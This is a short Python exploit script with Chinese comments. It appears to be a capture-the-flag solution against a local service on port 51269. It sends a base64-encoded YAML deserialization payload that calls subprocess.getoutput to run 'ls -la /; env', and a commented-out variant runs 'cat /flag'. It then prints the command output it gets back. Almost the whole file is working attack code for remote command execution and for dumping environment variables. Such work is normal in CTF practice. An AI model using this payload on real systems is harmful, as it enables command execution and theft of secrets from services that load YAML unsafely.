import socket
import time
import base64

HOST = '127.0.0.1'
PORT = 51269  # 确认端口号

# ==========================================
# 核心修改点：使用 getoutput 替代 check_output
# 1. getoutput 返回的是字符串 (String)，JSON 可以正常打印
# 2. getoutput 接受字符串命令，所以参数写成 ['cat /flag']
# ==========================================
# yaml_content = "!!python/object/apply:subprocess.getoutput ['cat /flag']"
# 修改 Payload:
# 1. ls -la /  -> 列出根目录下的所有文件（看看有没有 flag 或 flag.txt）
# 2. env       -> 打印所有环境变量（Flag 经常藏在这里，比如 GZCTF_FLAG）
yaml_content = "!!python/object/apply:subprocess.getoutput ['ls -la /; env']"

# Base64 编码
encoded_payload = base64.b64encode(yaml_content.encode()).decode()

print(f"[*] 新 Payload: {yaml_content}")
print(f"[*] Base64: {encoded_payload}")

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    print(f"[+] 已连接到 {HOST}:{PORT}")

    # 接收欢迎语
    time.sleep(1)
    try:
        print(s.recv(8192).decode(errors='ignore'))
    except:
        pass

    # 发送 Payload
    print("[*] 正在发送 Payload...")
    s.sendall(encoded_payload.encode() + b'\n')

    # 等待结果
    print("[*] 等待结果...\n" + "="*40)
    while True:
        data = s.recv(4096)
        if not data: break
        print(data.decode(errors='ignore'), end='')

except Exception as e:
    print(f"\n[-] 发生错误: {e}")
finally:
    s.close()